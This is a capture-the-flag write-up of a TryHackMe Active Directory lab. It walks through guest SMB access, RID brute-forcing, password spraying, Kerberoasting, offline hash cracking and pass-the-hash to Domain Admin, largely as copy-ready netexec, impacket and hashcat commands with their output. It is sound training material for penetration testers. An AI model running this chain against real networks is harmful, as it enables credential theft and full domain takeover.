```
> root@kyle.exe:~$ cat soupedecode_01.log
> [ status: DOMAIN COMPROMISED ]
> [ category: active directory / windows ]
> [ difficulty: easy ]
```

# SoupeDecode 01 — TryHackMe

**Room:** [tryhackme.com/room/soupedecode01](https://tryhackme.com/room/soupedecode01)
**Category:** Windows / Active Directory
**Difficulty:** Easy
**Attack path:** Guest SMB → RID Bruteforce → Password Spray → Kerberoasting → Hash Spray → Pass-the-Hash → Domain Admin

---

## // 00 — Briefing

First Active Directory box. Stepping out of web exploitation and OSINT territory
into full Windows domain compromise. This is the kind of attack chain that shows
up in real internal pentests — no CVEs, no fancy exploits, just methodical
enumeration and classic AD misconfigurations chained together until the whole
domain falls over.

Target: a single Domain Controller (`DC01`) sitting on `SOUPEDECODE.LOCAL`.

---

## // 01 — Recon

Standard full TCP sweep first:

```bash
sudo nmap -p- --min-rate=10000 -Pn <TARGET_IP>
```

```
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
9389/tcp  open  adws
```

Kerberos + LDAP + SMB all open on the same host = textbook Domain Controller
fingerprint. Followed up with `netexec` (nxc) to pull the domain and hostname
straight off SMB:

```bash
nxc smb <TARGET_IP>
```

```
SMB   <TARGET_IP>  445  DC01  [*] Windows Server 2022 Build 20348 x64 
                                  (name:DC01) (domain:SOUPEDECODE.LOCAL) 
                                  (signing:True) (SMBv1:False)
```

Domain: `SOUPEDECODE.LOCAL` — added to `/etc/hosts` and moved on.

---

## // 02 — Guest Foothold

Anonymous null session got denied, but a `guest` account with a blank
password authenticated cleanly:

```bash
nxc smb <TARGET_IP> -u '' -p ''      # denied
nxc smb <TARGET_IP> -u 'guest' -p '' # [+] accepted
```

Low privilege, but enough of an authenticated session to abuse SMB's RID
translation.

---

## // 03 — RID Bruteforce

With a valid (if low-priv) session on IPC$, walked the SID/RID space to
enumerate every domain account:

```bash
nxc smb <TARGET_IP> -u 'guest' -p '' --rid-brute
```

Returned **1083 usernames** — a mix of randomly-generated noise accounts and
a small, clearly deliberate cluster of service accounts:

```
firewall_svc
backup_svc
web_svc
monitoring_svc
admin
```

Tried common passwords against that cluster first — no hits. Time to widen
the net.

---

## // 04 — Password Spray: Username as Password

Rather than brute-forcing blind, sprayed every account against **its own
username** as a password — a common lazy-default misconfig:

```bash
nxc smb <TARGET_IP> -u users.txt -p users.txt --no-brute --continue-on-success
```

`--no-brute` pairs the lists line-by-line instead of cross-multiplying, so
this ran in ~1083 attempts instead of over a million.

```
[+] SOUPEDECODE.LOCAL\ybob317:ybob317
```

Foothold secured. (Watch for `(Guest)` tags on "successful" logins — SMB
silently falls back to Guest on failed creds when guest access is enabled.
Those are false positives, not real hits.)

---

## // 05 — Flag #1

With `ybob317`, `Users`, `NETLOGON`, and `SYSVOL` shares opened up:

```bash
nxc smb <TARGET_IP> -u ybob317 -p ybob317 --shares
smbclient //<TARGET_IP>/Users -U 'ybob317%ybob317'
```

Flag sitting right in the user's own Desktop folder:

```
\ybob317\Desktop\user.txt
```

---

## // 06 — Kerberoasting

Any authenticated domain user can request a Kerberos service ticket (TGS)
for any account with a Service Principal Name (SPN) — no elevated privilege
required. Requested tickets for every SPN-bearing account:

```bash
GetUserSPNs.py SOUPEDECODE.LOCAL/ybob317:ybob317 -dc-ip <TARGET_IP> -request -outputfile spns.hash
```

```
FTP/FileServer    file_svc
FW/ProxyServer     firewall_svc
HTTP/BackupServer  backup_svc
HTTP/WebServer     web_svc
HTTPS/MonitoringServer  monitoring_svc
```

All five service accounts had `PasswordLastSet` over a year old and
`LastLogon: <never>` — classic set-and-forget service account smell. That
staleness is exactly why these are prime Kerberoast targets: no rotation
policy, no interactive logon prompts, weak passwords quietly rotting for
years.

Cracked offline with hashcat:

```bash
hashcat -m 13100 spns.hash rockyou.txt
```

```
file_svc → Password123!!
```

---

## // 07 — Pivot: The Backup Share

New credential, new visibility. `file_svc` unlocked a share `ybob317`
couldn't see:

```bash
nxc smb <TARGET_IP> -u file_svc -p 'Password123!!' --shares
smbclient //<TARGET_IP>/backup -U 'file_svc%Password123!!'
```

Sitting inside: `backup_extract.txt` — a leftover SAM-style dump with NTLM
hashes for every server's local admin account.

```
FileServer$:2065:aad3b435b...:[REDACTED]:::
WebServer$:2119:aad3b435b...:[REDACTED]:::
...
```

---

## // 08 — Hash Spray → Pass-the-Hash

Split usernames and NTLM hashes into paired files and sprayed all 10
computer accounts against the DC using their hashes directly — no cracking
needed, NTLM auth doesn't require plaintext:

```bash
cut -d: -f1 backup_extract.txt > svc_names.txt
cut -d: -f4 backup_extract.txt > svc_hashes.txt
nxc smb <TARGET_IP> -u svc_names.txt -H svc_hashes.txt --no-brute --continue-on-success
```

```
[+] SOUPEDECODE.LOCAL\FileServer$:[REDACTED] (Pwn3d!)
```

`FileServer$` came back flagged `(Pwn3d!)` — full admin rights on the DC,
courtesy of Enterprise Admins group membership.

---

## // 09 — Domain Admin & Flag #2

Full Pass-the-Hash into a semi-interactive shell:

```bash
smbexec.py SOUPEDECODE.LOCAL/'FileServer$'@<TARGET_IP> \
  -hashes [REDACTED]:[REDACTED]
```

```
C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
```

Domain Controller: compromised. 🔻

---

## // 10 — Chain Summary

```
guest smb session (no creds)
  → RID bruteforce (1083 usernames enumerated)
    → username=password spray (ybob317 foothold)
      → user.txt captured
      → kerberoasting (5 SPN accounts hashed)
        → offline crack (file_svc cracked)
          → backup share access (leaked NTLM hashes)
            → hash spray (FileServer$ = Pwn3d!)
              → pass-the-hash (Domain Admin)
                → root.txt captured
```

Every step's visibility depended entirely on which account was in hand at
that moment. That's the real lesson of AD enumeration — privilege isn't
binary, it's a chain of doors, and each cracked credential opens the next
one.

---

## // 11 — Takeaways

- **Guest access on a DC is a gift.** Even read-only IPC$ access enables full
  user enumeration via RID bruteforce.
- **Username-as-password is still alive and well.** Always worth a fast,
  low-noise spray before reaching for a full wordlist.
- **Service accounts rot.** Long-lived SPNs with no password rotation are
  Kerberoasting's favorite target — the technique doesn't need elevated
  privilege, just an authenticated session.
- **Leftover backup files are landmines.** A forgotten `backup_extract.txt`
  with plaintext NTLM hashes turned a mid-tier credential into full domain
  compromise.
- **Pass-the-Hash still works.** No password cracking required once you
  have the hash — NTLM auth takes it directly.

```
> root@kyle.exe:~$ echo "AD box #1: cleared"
AD box #1: cleared
```

---

*kyle.exe // field notes*
